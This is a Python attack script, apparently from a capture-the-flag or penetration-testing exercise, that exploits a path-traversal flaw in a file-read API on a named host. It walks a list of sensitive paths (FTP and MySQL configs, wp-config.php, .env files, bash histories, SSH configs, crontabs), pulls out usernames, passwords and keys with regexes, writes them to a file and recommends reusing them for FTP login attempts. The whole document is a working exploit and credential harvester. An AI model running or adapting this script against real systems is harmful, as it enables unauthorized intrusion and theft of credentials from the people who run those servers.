#!/usr/bin/env python3
"""
Extended file reader for FTP credential hunting
Looks for config files, databases, and other potential credential sources
"""

import requests
import re
import json

BASE_URL = "http://www.edu.stf/api/read.php?file="

# Additional files that might contain FTP credentials
credential_files = [
    # Config files
    "../../../../../../../etc/vsftpd.conf",
    "../../../../../../../etc/vsftpd/vsftpd.conf",
    "../../../../../../../etc/proftpd/proftpd.conf",
    "../../../../../../../etc/pure-ftpd/pure-ftpd.conf",
    "../../../../../../../etc/wu-ftpd/ftpusers",
    "../../../../../../../etc/ftpusers",
    "../../../../../../../etc/ftpchroot",
    
    # User-specific configs
    "../../../../../../../home/ftp/.ftpaccess",
    "../../../../../../../home/ftpuser/.ftpaccess",
    "../../../../../../../root/.ftpaccess",
    
    # Database files
    "../../../../../../../var/lib/mysql/mysql/user.MYD",
    "../../../../../../../var/lib/mysql/mysql/user.frm",
    "../../../../../../../etc/mysql/my.cnf",
    "../../../../../../../root/.mysql_history",
    
    # Web app configs
    "../../../../../../../var/www/html/config.php",
    "../../../../../../../var/www/html/wp-config.php",
    "../../../../../../../var/www/html/configuration.php",
    "../../../../../../../var/www/html/settings.php",
    "../../../../../../../var/www/html/config/database.php",
    "../../../../../../../var/www/html/.env",
    
    # Application configs
    "../../../../../../../opt/app/config.json",
    "../../../../../../../etc/app/config.ini",
    "../../../../../../../home/app/.env",
    
    # History files (might contain passwords in commands)
    "../../../../../../../root/.bash_history",
    "../../../../../../../home/heavy/.bash_history",
    "../../../../../../../home/cm/.bash_history",
    "../../../../../../../home/ptuseredu/.bash_history",
    
    # SSH configs (sometimes contain FTP info)
    "../../../../../../../root/.ssh/config",
    "../../../../../../../etc/ssh/sshd_config",
    
    # System files
    "../../../../../../../proc/version",
    "../../../../../../../etc/issue",
    "../../../../../../../etc/hostname",
    "../../../../../../../etc/crontab",
    "../../../../../../../var/spool/cron/crontabs/root",
]

def extract_credentials(text, filename):
    """Extract potential credentials from text"""
    credentials = []
    
    # Common credential patterns
    patterns = [
        # user:pass format
        r'(\w+):([^\s:]+)',
        # username=value, password=value
        r'username[=:\s]+([^\s]+).*password[=:\s]+([^\s]+)',
        r'user[=:\s]+([^\s]+).*pass[=:\s]+([^\s]+)',
        # FTP specific
        r'ftp_user[=:\s]+([^\s]+)',
        r'ftp_pass[=:\s]+([^\s]+)',
        r'ftp_password[=:\s]+([^\s]+)',
        # MySQL/DB credentials
        r'mysql.*user[=:\s]+([^\s]+)',
        r'mysql.*password[=:\s]+([^\s]+)',
        r'db_user[=:\s]+([^\s]+)',
        r'db_pass[=:\s]+([^\s]+)',
        # Web app credentials
        r"'username'\s*=>\s*'([^']+)'",
        r"'password'\s*=>\s*'([^']+)'",
        r'"username":\s*"([^"]+)"',
        r'"password":\s*"([^"]+)"',
    ]
    
    for pattern in patterns:
        matches = re.findall(pattern, text, re.IGNORECASE)
        for match in matches:
            if isinstance(match, tuple):
                credentials.extend(match)
            else:
                credentials.append(match)
    
    # Look for hardcoded passwords
    hardcoded_patterns = [
        r'password\s*=\s*["\']([^"\']+)["\']',
        r'passwd\s*=\s*["\']([^"\']+)["\']',
        r'secret\s*=\s*["\']([^"\']+)["\']',
        r'key\s*=\s*["\']([^"\']+)["\']',
    ]
    
    for pattern in hardcoded_patterns:
        matches = re.findall(pattern, text, re.IGNORECASE)
        credentials.extend(matches)
    
    return list(set(credentials))  # Remove duplicates

def fetch_file(path):
    """Fetch a single file and analyze it"""
    url = BASE_URL + path
    try:
        r = requests.get(url, timeout=5)
        if r.status_code == 200 and len(r.text.strip()) > 0:
            print(f"\n[+] Found file: {path}")
            print(f"--- Preview (first 300 chars) ---")
            print(r.text[:300])
            
            # Extract potential credentials
            creds = extract_credentials(r.text, path)
            if creds:
                print(f"\n[*] Potential credentials found:")
                for cred in creds:
                    print(f"    {cred}")
            
            return r.text
        else:
            print(f"[-] Not found: {path}")
            return None
    except requests.RequestException as e:
        print(f"[!] Error fetching {path}: {e}")
        return None

def main():
    """Main function"""
    print("=== Extended FTP Credential Hunter ===")
    print("Looking for config files, databases, and other credential sources...\n")
    
    found_files = []
    all_credentials = set()
    
    for file_path in credential_files:
        content = fetch_file(file_path)
        if content:
            found_files.append(file_path)
            creds = extract_credentials(content, file_path)
            all_credentials.update(creds)
    
    print(f"\n=== SUMMARY ===")
    print(f"Files found: {len(found_files)}")
    print(f"Unique potential credentials: {len(all_credentials)}")
    
    if all_credentials:
        print(f"\n[+] All extracted credentials:")
        for cred in sorted(all_credentials):
            print(f"    {cred}")
        
        # Save to file
        with open('extracted_credentials.txt', 'w') as f:
            for cred in sorted(all_credentials):
                f.write(f"{cred}\n")
        print(f"\n[*] Credentials saved to extracted_credentials.txt")
    
    print(f"\n[*] Recommendation: Add these to your wordlists and try FTP login")

if __name__ == "__main__":
    main()
